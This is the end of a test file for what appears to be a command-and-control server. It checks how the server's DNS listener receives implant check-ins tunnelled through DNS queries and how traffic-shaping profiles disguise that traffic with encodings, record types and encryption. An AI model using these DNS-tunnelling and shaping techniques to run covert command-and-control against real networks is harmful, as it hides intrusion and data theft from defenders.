      "10.1.0.4", "deadbeefdeadbeef").should be_nil

    # A fetch before the request completes has nothing to serve yet, and
    # an incomplete (full-size) data chunk only earns the empty ACK.
    agent = Halite.provision_agent("dns-early", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key,
      os_info: JSON::Any.new({"hostname" => JSON::Any.new("x" * 200)}))
    stream = dns_b32_encode(body)
    reply = Halite.handle_datagram(dns_query("ea01", "0", stream[0, Halite::DNS_CHUNK_MAX],
      "zone.example", tid), "10.1.0.4", listener.id).not_nil!
    dns_reply_txt(reply, tid).should eq ""
    reply = Halite.handle_datagram(dns_query("ea01", "f0", "", "zone.example", tid),
      "10.1.0.4", listener.id).not_nil!
    dns_reply_txt(reply, tid).should eq ""
  end

  it "answers real UDP datagrams on a dns listener" do
    client = api_client
    headers = auth_headers
    port = Halite::TEST_DNS_PORT

    # Creating the listener over the API binds its UDP socket; the whole
    # record (kind + domain) rides the response.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-udp","host":"127.0.0.1","port":#{port},"sleep":45,"jitter":10,"kind":"dns","domain":"udp.example"}))
    response.status_code.should eq 201
    listener = JSON.parse(response.body)["listener"]
    listener_id = listener["id"].as_s
    listener["kind"].as_s.should eq "dns"
    listener["domain"].as_s.should eq "udp.example"
    listener["listening"].as_bool.should be_true

    agent = Halite.provision_agent("dns-udp", listener_id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)
    stream = dns_b32_encode(body)

    udp = UDPSocket.new
    udp.bind("127.0.0.1", 0)
    udp.read_timeout = 2.seconds
    begin
      tid = 0x7171_u16
      udp.send(dns_query("ud01", "0", stream, "udp.example", tid),
        Socket::IPAddress.new("127.0.0.1", port))
      buf = Bytes.new(1500)
      size, _remote = udp.receive(buf)
      reply = dns_reply_txt(buf[0, size], tid)
      reply.empty?.should be_false
    ensure
      udp.close
    end

    response = client.delete("/api/v1/listeners/#{listener_id}", headers)
    response.status_code.should eq 200
  end

  it "validates dns listener kind and domain" do
    client = api_client
    headers = auth_headers
    port = Halite::TEST_DNS_PORT2

    # dns requires a domain; the charset is letters/digits/dot/dash.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-nodom","host":"127.0.0.1","port":#{port},"kind":"dns"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-bad","host":"127.0.0.1","port":#{port},"kind":"dns","domain":"bad domain!"}))
    response.status_code.should eq 400
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-kind","host":"127.0.0.1","port":#{port},"kind":"quic"}))
    response.status_code.should eq 400

    # A valid dns listener binds its UDP socket.
    response = client.post("/api/v1/listeners", headers,
      %({"name":"spec-dns-ok","host":"127.0.0.1","port":#{port},"kind":"dns","domain":"ok.example"}))
    response.status_code.should eq 201
    listener = JSON.parse(response.body)["listener"]
    listener_id = listener["id"].as_s
    listener["kind"].as_s.should eq "dns"
    listener["domain"].as_s.should eq "ok.example"
    listener["listening"].as_bool.should be_true

    # Listeners are immutable: kind/domain cannot change after creation.
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"kind":"http"}))
    response.status_code.should eq 400
    response = client.patch("/api/v1/listeners/#{listener_id}", headers, %({"domain":"other.example"}))
    response.status_code.should eq 400
    # The stored kind/domain survive the rejected PATCHes.
    response = client.get("/api/v1/listeners/#{listener_id}", headers)
    unchanged = JSON.parse(response.body)["listener"]
    unchanged["kind"].as_s.should eq "dns"
    unchanged["domain"].as_s.should eq "ok.example"

    client.delete("/api/v1/listeners/#{listener_id}", headers).status_code.should eq 200
  end

  it "drops queries for a disabled listener" do
    listener = Halite.store.create_listener("spec-dns-toggle", "127.0.0.1", 39_342,
      kind: "dns", domain: "toggle.example")
    agent = Halite.provision_agent("dns-toggle", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)
    query = dns_query("tg01", "0", dns_b32_encode(body), "toggle.example")

    # Enabled: the query gets an answer.
    Halite.handle_datagram(query, "10.9.0.1", listener.id).should_not be_nil

    # Disabled: the datagram is dropped outright (the implant retries on
    # its next beacon; a UDP listener has no connection to refuse).
    Halite.store.update_listener(listener.id, enabled: false)
    Halite.handle_datagram(query, "10.9.0.1", listener.id).should be_nil

    # Re-enabled: answering resumes.
    Halite.store.update_listener(listener.id, enabled: true)
    Halite.handle_datagram(query, "10.9.0.1", listener.id).should_not be_nil

    Halite.store.delete_listener(listener.id)
  end
end

describe "DNS shaping (malleable profiles)" do
  it "runs a fully shaped exchange (prefixes, sid_chars, label layout, hex)" do
    profile_json = %({"dns":{"qtype":"TXT","rtype":"same","encoding":"hex","label_max":20,"labels_per_query":2,"sid_chars":8,"prefix_labels":["v1","nx"]}})
    profile = Halite::Profile.parse(JSON.parse(profile_json), "dns")
    listener = Halite.store.create_listener("spec-dns-shape-hex", "127.0.0.1", 39_343,
      kind: "dns", domain: "shapehex.example", profile: profile.to_json)
    agent = Halite.provision_agent("dns-shape-hex", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)

    # 20-char labels x 2 per query = 40-char chunks: the (hex) stream
    # spans several request chunks. The prefix labels make the shaped
    # layout unmistakable — a legacy parse would read "v1" as the sid and
    # "nx" as a non-numeric seq and drop the query.
    ex = dns_shaped_exchange(listener.id, "10.3.0.1", "abcdef01", body,
      "shapehex.example", 0x5348_u16,
      qtype: "TXT", rtype: "same", encoding: "hex", label_max: 20,
      labels_per_query: 2, prefixes: ["v1", "nx"])
    info = Halite::Wire.parse_checkin_reply(ex[:frame])
    info.sleep.should eq 30
    info.jitter.should eq 20
    info.tasks.should be_empty
    # The answer stream rides the shaped codec (hex), not legacy base32.
    ex[:chars].should match /\A[0-9a-f]+\z/
  end

  it "answers per the resolved rtype, including multi-record A/AAAA" do
    cases = [
      {"A", "A", 1_u16, 4},
      {"AAAA", "AAAA", 28_u16, 16},
      {"CNAME", "CNAME", 5_u16, 0},
      {"MX", "MX", 15_u16, 0},
      {"NULL", "NULL", 10_u16, 0},
      {"TXT", "AAAA", 28_u16, 16}, # an explicit rtype overrides "same"
    ]
    cases.each_with_index do |(qtype, rtype_name, rcode, width), i|
      profile = Halite::Profile.parse(
        JSON.parse(%({"dns":{"qtype":"#{qtype}","rtype":"#{rtype_name}"}})), "dns")
      listener = Halite.store.create_listener("spec-dns-rt-#{i}", "127.0.0.1",
        39_344 + i, kind: "dns", domain: "rt#{i}.example",
        profile: profile.to_json)
      agent = Halite.provision_agent("dns-rt-#{i}", listener.id)
      body = implant_checkin_body(agent_id: agent.id, key: agent.key)
      ex = dns_shaped_exchange(listener.id, "10.3.1.#{i}", "000#{i}", body,
        "rt#{i}.example", (0x6060 + i).to_u16,
        qtype: qtype, rtype: rtype_name)
      Halite::Wire.parse_checkin_reply(ex[:frame]).tasks.should be_empty

      data_replies = ex[:replies].reject { |recs| recs.empty? }
      data_replies.should_not be_empty
      data_replies.each do |recs|
        recs.each { |r| r.rtype.should eq rcode }
        if width > 0 # A / AAAA: fixed-width records, char total in record 0
          recs.each { |r| r.rdata.bytesize.should eq width }
          total = (recs.first.rdata[0].to_i << 8) | recs.first.rdata[1].to_i
          dns_shaped_chars(recs).size.should eq total
        elsif rtype_name == "MX"
          # MX rdata starts with the 16-bit preference (0).
          recs.first.rdata[0].should eq 0_u8
          recs.first.rdata[1].should eq 0_u8
        elsif rtype_name == "NULL"
          # One generic record per chunk, the chars verbatim.
          recs.size.should eq 1
          String.new(recs.first.rdata).should eq dns_shaped_chars(recs)
        end
      end
    end
  end

  it "crypts the whole exchange when the profile enables crypt" do
    key = shaped_crypt_key
    profile_json = %({"dns":{"qtype":"CNAME","rtype":"same","encoding":"base64url"},"crypt":{"enabled":true,"mode":"aes","key":"#{key.hexstring}"}})
    profile = Halite::Profile.parse(JSON.parse(profile_json), "dns")
    listener = Halite.store.create_listener("spec-dns-crypt", "127.0.0.1", 39_350,
      kind: "dns", domain: "crypt1.example", profile: profile.to_json)
    agent = Halite.provision_agent("dns-crypt", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)

    ex = dns_shaped_exchange(listener.id, "10.3.2.1", "cy01", body,
      "crypt1.example", 0x6372_u16,
      qtype: "CNAME", rtype: "same", encoding: "base64url",
      crypt_mode: "aes", crypt_key: key)
    Halite::Wire.parse_checkin_reply(ex[:frame]).tasks.should be_empty
    # The wire chars are the CIPHERTEXT's encoding, not the frame's, and
    # stay inside the base64url alphabet.
    ex[:chars].should_not eq shaped_encode("base64url", ex[:frame])
    ex[:chars].should match /\A[A-Za-z0-9_-]+\z/
  end

  it "supports sid_chars 0 (the shaped layout drops the sid label)" do
    profile = Halite::Profile.parse(JSON.parse(%({"dns":{"sid_chars":0,"encoding":"hex"}})), "dns")
    listener = Halite.store.create_listener("spec-dns-nosid", "127.0.0.1", 39_351,
      kind: "dns", domain: "nosid.example", profile: profile.to_json)
    agent = Halite.provision_agent("dns-nosid", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)

    # An empty sid emits no sid label; the shaped name is
    # <seq>.<data labels>.<zone> and the session keys on the client ip.
    ex = dns_shaped_exchange(listener.id, "10.3.3.1", "", body,
      "nosid.example", 0x6e30_u16, qtype: "TXT", encoding: "hex")
    Halite::Wire.parse_checkin_reply(ex[:frame]).tasks.should be_empty
  end

  it "falls back to the legacy wire for pre-profile payloads" do
    # A strongly shaped profile: prefixes, 8-char sid, hex, AAAA, tiny
    # labels. A legacy query (4-char sid, no prefixes, QTYPE TXT, base32)
    # misses the shaped layout everywhere and must still get the fixed
    # legacy contract: a full TXT/base32 exchange.
    profile_json = %({"dns":{"qtype":"AAAA","rtype":"same","encoding":"hex","label_max":10,"labels_per_query":1,"sid_chars":8,"prefix_labels":["a","b"]}})
    profile = Halite::Profile.parse(JSON.parse(profile_json), "dns")
    listener = Halite.store.create_listener("spec-dns-legacyfb", "127.0.0.1", 39_352,
      kind: "dns", domain: "legacyfb.example", profile: profile.to_json)
    agent = Halite.provision_agent("dns-legacyfb", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)

    response = dns_exchange(listener.id, "10.3.4.1", "lg01", body, "legacyfb.example")
    info = Halite::Wire.parse_checkin_reply(response)
    info.sleep.should eq 30
    info.jitter.should eq 20
    info.tasks.should be_empty
  end

  it "reassembles a multi-chunk shaped upload with progress announcement" do
    profile = Halite::Profile.parse(
      JSON.parse(%({"dns":{"qtype":"TXT","encoding":"base32","label_max":10,"labels_per_query":2,"sid_chars":6,"prefix_labels":["q"]}})), "dns")
    listener = Halite.store.create_listener("spec-dns-multi", "127.0.0.1", 39_353,
      kind: "dns", domain: "multi.example", profile: profile.to_json)
    agent = Halite.provision_agent("dns-multi", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key,
      os_info: JSON::Any.new({"hostname" => JSON::Any.new("x" * 200)}))

    # 10-char labels x 2 = 20-char chunks: the padded identity spans many
    # request chunks, so the driver announces the packet total ("pu") with
    # the agent id — the shaped analogue of the legacy progress test.
    ex = dns_shaped_exchange(listener.id, "10.3.5.1", "abcdef", body,
      "multi.example", 0x6d75_u16, qtype: "TXT", label_max: 10,
      labels_per_query: 2, prefixes: ["q"], announce_agent: agent.id)
    info = Halite::Wire.parse_checkin_reply(ex[:frame])
    info.sleep.should eq 30
    info.tasks.should be_empty
  end
end

describe "DNS shaping P3 (qtypes fallback, label-allocation mapping)" do
  it "rides the qtypes fallback list and falls back to legacy outside it" do
    profile_json = %({"dns":{"qtype":"TXT","rtype":"same","encoding":"base32","qtypes":["A"]}})
    profile = Halite::Profile.parse(JSON.parse(profile_json), "dns")
    listener = Halite.store.create_listener("spec-dns-qtypes", "127.0.0.1", 39_354,
      kind: "dns", domain: "qtypes.example", profile: profile.to_json)
    agent = Halite.provision_agent("dns-qtypes", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key)

    # A fallback qtype (dns.qtypes, dnscat2-style) rides the shaped
    # layout: the server accepts it, rtype "same" follows the query, so
    # the answer records are A-typed and the check-in processes.
    ex = dns_shaped_exchange(listener.id, "10.3.8.1", "qt01", body,
      "qtypes.example", 0x7174_u16, qtype: "A", rtype: "same")
    Halite::Wire.parse_checkin_reply(ex[:frame]).tasks.should be_empty
    ex[:replies].reject { |recs| recs.empty? }.each do |recs|
      recs.each { |r| r.rtype.should eq 1_u16 } # A
    end

    # NULL is OUTSIDE the allowed set: the shaped layout does not line
    # up, so the fixed legacy contract answers (always TXT records) —
    # the driver asks for TXT explicitly to pin that.
    ex2 = dns_shaped_exchange(listener.id, "10.3.8.2", "qt02", body,
      "qtypes.example", 0x7175_u16, qtype: "NULL", rtype: "TXT")
    Halite::Wire.parse_checkin_reply(ex2[:frame]).tasks.should be_empty
    ex2[:replies].reject { |recs| recs.empty? }.each do |recs|
      recs.each { |r| r.rtype.should eq 16_u16 } # TXT: the legacy answer
    end
  end

  it "carries a mapped check-in as the bare component stream" do
    profile_json = %({"dns":{"qtype":"TXT","encoding":"base32"},"mapping":{"checkin":{"identity":"data","os_info":"data","results":"data","uploads":"data","relays":"data"}}})
    profile = Halite::Profile.parse(JSON.parse(profile_json), "dns")
    listener = Halite.store.create_listener("spec-dns-map", "127.0.0.1", 39_355,
      kind: "dns", domain: "map1.example", profile: profile.to_json)
    agent = Halite.provision_agent("dns-map", listener.id)
    frame = implant_checkin_body(agent_id: agent.id, key: agent.key,
      os_info: JSON::Any.new({"hostname" => JSON::Any.new("mapped-pc")}),
      results: [JSON::Any.new({"task_id" => JSON::Any.new(3_i64), "status" => JSON::Any.new("done")})])

    # The mapped wire carries the components' TLV records with NO frame
    # header (the canonical stream): the server re-wraps a fresh
    # check-in frame at reassembly, so a processed reply is the proof.
    stream = profile.dns_checkin_stream(frame)
    stream.should_not eq frame
    ex = dns_shaped_exchange(listener.id, "10.3.9.1", "mp01", stream,
      "map1.example", 0x6d30_u16)
    reply = Halite::Wire.parse_checkin_reply(ex[:frame])
    reply.sleep.should eq 30
    reply.tasks.should be_empty
  end

  it "reassembles a netbiosu-shaped stream up to the full request cap" do
    # netbios IS hex (the CS name for it), so shaped reassembly must size
    # its char cap at 2 chars/raw byte — base64's 4/3 sizing would
    # silently truncate the stream past ~5.6KB raw and the shaped parse
    # would fall back to legacy. 6.9KB raw -> ~13.8K encoded chars: over
    # the old cap (11280), under the fixed one (16896 = (8192+256)*2+16)
    # and under DNS_MAX_REQUEST itself (8192 raw).
    profile_json = %({"dns":{"qtype":"TXT","encoding":"netbiosu"}})
    profile = Halite::Profile.parse(JSON.parse(profile_json), "dns")
    listener = Halite.store.create_listener("spec-dns-nb", "127.0.0.1", 39_356,
      kind: "dns", domain: "nb.example", profile: profile.to_json)
    agent = Halite.provision_agent("dns-nb", listener.id)
    body = implant_checkin_body(agent_id: agent.id, key: agent.key,
      os_info: JSON::Any.new({"hostname" => JSON::Any.new("u" * 6900)}))

    ex = dns_shaped_exchange(listener.id, "10.3.10.1", "nb01", body,
      "nb.example", 0x6e30_u16, encoding: "netbiosu")
    reply = Halite::Wire.parse_checkin_reply(ex[:frame])
    reply.sleep.should eq 30
    reply.tasks.should be_empty
  end
end

def api_client
  HTTP::Client.new("127.0.0.1", port: Halite::TEST_PORT, tls: false)
end

def auth_headers
  HTTP::Headers{"Authorization" => "Bearer #{Halite::TEST_TOKEN}", "Content-Type" => "application/json"}
end